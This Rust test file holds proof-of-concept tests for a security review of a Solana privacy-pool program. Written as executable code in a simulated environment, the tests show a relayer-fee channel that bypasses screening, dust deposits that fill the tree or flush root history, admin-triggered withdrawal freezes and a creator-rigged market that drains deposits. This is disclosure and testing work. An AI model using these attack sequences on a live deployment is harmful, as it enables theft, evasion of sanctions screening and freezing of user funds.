//! Proofs of concept for docs/solana/reviews/program-review-2026-12-02.md (independent review, 2 Dec 2026).
//! Each test passes when the described weakness is present (it asserts the bad outcome).
use veiled_tests::*;

fn usdc_notes(env: &Env, w: usize) -> Vec<usize> {
    env.unspent(w, (KIND_BALANCE, USDC_ASSET, 0))
}

/// A raw 1-micro-USDC deposit that does not touch the host mirror (used once the mirror is deliberately out of sync).
fn raw_dust_deposit(env: &mut Env, w: usize) -> Res {
    let key = env.wallets[w].key();
    let att = env.attestation_ix(&key, env.now() + 600);
    let ix = env.deposit_ix(&key, env.wallet_usdc(w), 1, random_field(), vec![]);
    let kp = env.wallets[w].kp.insecure_clone();
    env.send(&[att, ix], &[&kp])
}

// ------------------------------------------------------------------------------------------------ F-01 (critical)

/// B1 / A3 bypass: the relayer fee is unbounded and its recipient is any token account the prover picks, and the
/// `relayer` signer is any key. A depositor moves 99 % of a note to an unscreened third party, privately (BUY reveals
/// no origin), in one transaction.
#[test]
fn poc_f01_fee_channel_moves_value_to_any_wallet() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    env.deposit(alice, 100 * USDC).unwrap();
    let m = env.market(7);

    // Mallory: never screened, never deposited, unrelated to Alice on chain.
    let mallory = Keypair::new();
    let mallory_usdc = Pubkey::new_unique();
    env.token_account_at(mallory_usdc, &mallory.pubkey(), 0);

    // Alice proves a BUY of 100 USDC whose "relayer fee" is 99 USDC payable to Mallory (bound in extDataHash, so the
    // proof is valid exactly for that recipient). 1 USDC actually buys YES.
    let n = usdc_notes(&env, alice)[0];
    let mut s = Spend::new(alice, vec![n], ACTION_BUY, YES, Some(m), 100 * USDC);
    s.fee = 99 * USDC;
    let p = env.prepare_to(&s, mallory_usdc);
    assert_eq!(p.args.reveal_origin, 0);
    assert_eq!(p.args.origin_out, [0u8; 32]);

    // Self-relayed by a throwaway fee payer: no screening attestation, no origin reveal, no official relayer.
    let payer = Keypair::new();
    env.svm.airdrop(&payer.pubkey(), 10_000_000_000).unwrap();
    let mut acc = env.transact_accounts(&p);
    acc.relayer = payer.pubkey();
    let ix = env.transact_ix_with(p.nf1, p.nf2, p.args.clone(), acc);
    let sent = ok(env.send(&[ix], &[&payer]));

    assert_eq!(env.balance(&mallory_usdc), 99 * USDC, "99 USDC of Alice's note now sits in Mallory's wallet");
    let alice_key = env.wallets[alice].key();
    assert!(!sent.keys.contains(&alice_key), "nothing in the transaction names Alice");
    let lv = &cpi_events::<events::Leaves>(&sent)[0];
    assert_eq!(lv.action, ACTION_BUY);
    println!("F-01: Mallory received {} micro-USDC from a private BUY; Alice's origin never revealed", env.balance(&mallory_usdc));
}

/// Same channel through WITHDRAW: the screened recipient (the origin) gets 1 micro-USDC, the unscreened fee account
/// gets the rest. A3 screens only `recipient`, not the fee recipient.
#[test]
fn poc_f01b_withdraw_fee_skips_screening() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    env.deposit(alice, 50 * USDC).unwrap();
    let sink = Pubkey::new_unique();
    env.token_account_at(sink, &Keypair::new().pubkey(), 0);
    let n = usdc_notes(&env, alice)[0];
    let mut s = Spend::new(alice, vec![n], ACTION_WITHDRAW, 0, None, 50 * USDC);
    s.fee = 50 * USDC - 1;
    let p = env.prepare_to(&s, sink);
    let before = env.balance(&env.wallet_usdc(alice));
    ok(env.submit(&p));
    assert_eq!(env.balance(&env.wallet_usdc(alice)) - before, 1, "origin wallet receives 1 micro-USDC");
    assert_eq!(env.balance(&sink), 50 * USDC - 1, "unscreened fee account receives the rest");
}

// ------------------------------------------------------------------------------------------------ F-02 (high)

/// Cost of one tree insertion through a dust deposit: amount 1 micro-USDC, no minimum, the same attestation message
/// re-signed per instruction (and reusable for its whole TTL). Two deposits per legacy transaction.
fn dust_insert_cost(env: &mut Env, w: usize) -> (u64, u64) {
    let key = env.wallets[w].key();
    // First deposit pays the Depositor PDA rent; measure afterwards.
    raw_dust_deposit(env, w).map_err(|f| f.logs.join("\n")).unwrap();
    let before = env.lamports(&key);
    let att = env.attestation_ix(&key, env.now() + 3_000);
    let d1 = env.deposit_ix(&key, env.wallet_usdc(w), 1, random_field(), vec![]);
    let d2 = env.deposit_ix(&key, env.wallet_usdc(w), 1, random_field(), vec![]);
    let kp = env.wallets[w].kp.insecure_clone();
    let sent = ok(env.send(&[att.clone(), d1, att, d2], &[&kp]));
    let paid = before - env.lamports(&key);
    let cu = sent.cu.iter().copied().max().unwrap_or(0);
    println!("dust deposit: 2 inserts in one tx cost {paid} lamports; {cu} CU each; tx size {} B", sent.size);
    (paid / 2, cu)
}

/// A full tree (2^20 leaves = 2^19 inserts, NOTES #14) makes every exit revert: WITHDRAW always inserts a pair.
/// The fill is shown by writing `next_index` to the value 524,286 dust deposits would leave; the dust primitive and
/// its cost are measured for real above.
#[test]
fn poc_f02_full_tree_freezes_every_withdrawal() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    let n = env.deposit(alice, 100 * USDC).unwrap();
    // Alice's exit, proved now against the current root.
    let p = env.prepare(&Spend::new(alice, vec![n], ACTION_WITHDRAW, 0, None, 100 * USDC));

    let mallory = env.new_wallet(10 * USDC);
    let (lamports_per_insert, cu) = dust_insert_cost(&mut env, mallory);
    let inserts = 1u64 << 19;
    println!(
        "F-02: filling the tree takes {inserts} inserts ≈ {:.2} SOL in fees, {} micro-USDC, {:.1} G CU",
        (inserts * lamports_per_insert) as f64 / 1e9,
        inserts,
        (inserts * cu) as f64 / 1e9
    );

    // Fast-forward to the state after (2^19 − 4) more dust inserts: two leaves of room left.
    let mut t = env.tree();
    t.next_index = (1u64 << 20) - 2;
    env.write_tree(&t);
    ok(raw_dust_deposit(&mut env, mallory)); // last pair
    assert_eq!(env.tree().next_index, 1u64 << 20);
    assert!(env.tree().knows_root(&p.args.root), "Alice's root is still in the history");

    // Every exit is now impossible: the proof verifies, then insert_pair fails and the whole action reverts.
    assert_veiled_err(env.submit(&p), VeiledError::TreeFull);
    // Deposits too.
    assert_veiled_err(raw_dust_deposit(&mut env, mallory), VeiledError::TreeFull);
    assert_eq!(env.balance(&POOL_USDC_ADDRESS), 100 * USDC + 4, "Alice's 100 USDC stays locked in the pool");
}

// ------------------------------------------------------------------------------------------------ F-03 (medium)

/// 128 dust deposits push a pending proof's root out of the 128-root ring. One block holds ~250 deposits on the tree's
/// write budget, so this can be repeated every block for well under 0.001 SOL per flush.
#[test]
fn poc_f03_root_history_flush_blocks_pending_spends() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    let n = env.deposit(alice, 100 * USDC).unwrap();
    let p = env.prepare(&Spend::new(alice, vec![n], ACTION_WITHDRAW, 0, None, 100 * USDC));

    let mallory = env.new_wallet(USDC);
    let key = env.wallets[mallory].key();
    env.deposit(mallory, 1).unwrap(); // Depositor PDA rent paid here
    let before = env.lamports(&key);
    for _ in 0..126 {
        env.deposit(mallory, 1).unwrap();
    }
    assert!(env.tree().knows_root(&p.args.root), "after 127 inserts the root is the oldest kept");
    env.deposit(mallory, 1).unwrap();
    let paid = before - env.lamports(&key);
    assert!(!env.tree().knows_root(&p.args.root));
    assert_veiled_err(env.submit(&p), VeiledError::UnknownRoot);
    println!("F-03: 127 single dust deposits cost {paid} lamports ({:.6} SOL) and 127 micro-USDC", paid as f64 / 1e9);
}

// ------------------------------------------------------------------------------------------------ F-04 (medium)

/// The admin can freeze every private action, withdrawals included, with one update_config: min_fee has no upper
/// bound, and out_amount > fee >= min_fee becomes unsatisfiable. Rotating the screening signer (or a 1 s TTL) freezes
/// withdrawals alone. PRD §6 promises the admin "cannot freeze withdrawals".
#[test]
fn poc_f04_admin_can_freeze_withdrawals() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    let n = env.deposit(alice, 100 * USDC).unwrap();
    let admin = env.admin.insecure_clone();

    // 1. min_fee = u64::MAX.
    ok(env.update_config(&admin, veiled::ConfigUpdate { min_fee: Some(u64::MAX), ..Default::default() }, None));
    let mut s = Spend::new(alice, vec![n], ACTION_WITHDRAW, 0, None, 100 * USDC);
    s.fee = 100 * USDC - 1; // the largest fee any proof over this note can carry
    let p = env.prepare(&s);
    assert_veiled_err(env.submit(&p), VeiledError::FeeTooLow);
    ok(env.update_config(&admin, veiled::ConfigUpdate { min_fee: Some(MIN_FEE), ..Default::default() }, None));

    // 2. Screening signer rotated to a key nobody uses: every WITHDRAW lacks a valid attestation.
    let dead = Keypair::new().pubkey();
    ok(env.update_config(&admin, veiled::ConfigUpdate { screening_signer: Some(dead), ..Default::default() }, None));
    let p = env.prepare(&Spend::new(alice, vec![n], ACTION_WITHDRAW, 0, None, 100 * USDC));
    assert_veiled_err(env.submit(&p), VeiledError::BadAttestation);

    // The note is intact: restoring the config lets the same note exit.
    let screener = env.screener.pubkey();
    ok(env.update_config(&admin, veiled::ConfigUpdate { screening_signer: Some(screener), ..Default::default() }, None));
    ok(env.submit(&p));
}

// ------------------------------------------------------------------------------------------------ F-05 (medium)

/// Any pm-AMM market can be registered by anyone and is listed (BUY-able) at once. A market creator is its own
/// resolver and LP: a depositor buys the side the creator will resolve against, and the creator collects the stake
/// as LP. Value leaves the pool to an unscreened wallet with no origin reveal.
#[test]
fn poc_f05_creator_controlled_market_moves_value() {
    let mut env = Env::new();
    let alice = env.new_wallet(1_000 * USDC);
    env.deposit(alice, 1_000 * USDC).unwrap();

    // Mallory creates a thin market (100 USDC liquidity, 10 min) and registers it permissionlessly.
    let m = env.create_external_market(4242, 600, 5_000, 100 * USDC);
    let rr = Keypair::new();
    env.svm.airdrop(&rr.pubkey(), 10_000_000_000).unwrap();
    let ix = env.register_ix(&rr.pubkey(), &env.markets[m].clone());
    ok(env.send(&[ix], &[&rr]));
    let mk = env.markets[m].clone();
    assert!(env.record(&mk).listed, "listed on registration, no admin step");
    let mallory = env.creators[mk.creator.unwrap()].insecure_clone();
    let mallory_usdc = mk.creator_usdc;
    let start = env.balance(&mallory_usdc); // 0: the 100 USDC went in as liquidity

    // Alice privately buys YES with 1,000 USDC.
    let nn = usdc_notes(&env, alice)[0];
    ok(env.spend(&Spend::new(alice, vec![nn], ACTION_BUY, YES, Some(m), 1_000 * USDC)));

    // Before expiry Mallory withdraws her whole LP position (pm-AMM refuses LP withdrawals once resolved): she gets the
    // reserves, mostly NO after Alice's YES buy. At expiry she resolves NO and claims.
    let my_yes = Pubkey::new_unique();
    let my_no = Pubkey::new_unique();
    env.token_account_of(my_yes, &mk.yes_mint, &mallory.pubkey(), 0);
    env.token_account_of(my_no, &mk.no_mint, &mallory.pubkey(), 0);
    let lp = mk.lp(&mallory.pubkey());
    let lp_data = env.svm.get_account(&lp).expect("lp position").data;
    let shares = u128::from_le_bytes(lp_data[72..88].try_into().unwrap());
    let wd = Instruction {
        program_id: PM_AMM,
        accounts: veiled::pm_amm::client::accounts::WithdrawLiquidity {
            signer: mallory.pubkey(),
            market: mk.key,
            collateral_mint: env.usdc,
            yes_mint: mk.yes_mint,
            no_mint: mk.no_mint,
            lp_position: lp,
            user_yes: my_yes,
            user_no: my_no,
            token_program: TOKEN_PROGRAM_ID,
        }
        .to_account_metas(None),
        data: veiled::pm_amm::client::args::WithdrawLiquidity { shares_to_burn: shares }.data(),
    };
    let wd_res = env.send(&[wd], &[&mallory]);
    if let Err(f) = &wd_res {
        println!("withdraw_liquidity failed: {:?}\n{}", f.err, f.logs.join("\n"));
    }
    ok(wd_res);
    println!("F-05: after LP withdrawal Mallory holds YES {} / NO {}", env.balance(&my_yes), env.balance(&my_no));
    env.set_time(mk.end_ts);
    ok(env.resolve_external(m, NO));
    let claim = Instruction {
        program_id: PM_AMM,
        accounts: veiled::pm_amm::client::accounts::ClaimWinnings {
            signer: mallory.pubkey(),
            market: mk.key,
            collateral_mint: env.usdc,
            yes_mint: mk.yes_mint,
            no_mint: mk.no_mint,
            vault: mk.vault,
            user_yes: my_yes,
            user_no: my_no,
            user_collateral: mallory_usdc,
            token_program: TOKEN_PROGRAM_ID,
        }
        .to_account_metas(None),
        data: veiled::pm_amm::client::args::ClaimWinnings { amount: 0 }.data(),
    };
    ok(env.send(&[claim], &[&mallory]));
    let end = env.balance(&mallory_usdc);
    let gain = end as i128 - start as i128 - (100 * USDC) as i128;
    println!("F-05: Mallory put in 100 USDC of liquidity and took out {end} micro-USDC: net gain {gain} from Alice's private BUY");
    assert!(gain > (900 * USDC) as i128, "most of Alice's 1,000 USDC reached Mallory");
}

// ------------------------------------------------------------------------------------------------ F-06 (low)

/// Config.tvl only decreases on WITHDRAW. Losses in markets and fees never leave it, so the TVL cap fills up with
/// value that no longer exists and blocks deposits.
#[test]
fn poc_f06_tvl_drifts_up_and_blocks_deposits() {
    let mut env = Env::new();
    let admin = env.admin.insecure_clone();
    ok(env.update_config(&admin, veiled::ConfigUpdate { tvl_cap: Some(200 * USDC), ..Default::default() }, None));
    let alice = env.new_wallet(1_000 * USDC);
    env.deposit(alice, 200 * USDC).unwrap();
    let m = env.market(7);
    let n = usdc_notes(&env, alice)[0];
    ok(env.spend(&Spend::new(alice, vec![n], ACTION_BUY, YES, Some(m), 200 * USDC)));
    let mk = env.markets[m].clone();
    env.set_time(mk.end_ts);
    ok(env.resolve_external(m, NO));
    // The pool holds only losing shares; settlement is not needed for the point (print what pm-AMM does).
    match env.settle(m) {
        Ok(_) => println!("F-06: settle with only losing shares succeeded"),
        Err(f) => println!("F-06: settle with only losing shares failed: {:?}", f.err),
    }
    assert_eq!(env.balance(&POOL_USDC_ADDRESS), 0, "the pool holds nothing");
    assert_eq!(env.config().tvl, 200 * USDC, "but tvl still counts the lost 200 USDC");
    let bob = env.new_wallet(10 * USDC);
    let f = env.deposit(bob, USDC).err().expect("deposit should fail");
    assert_eq!(f.code(), Some(code_of(VeiledError::TvlCapExceeded)));
}
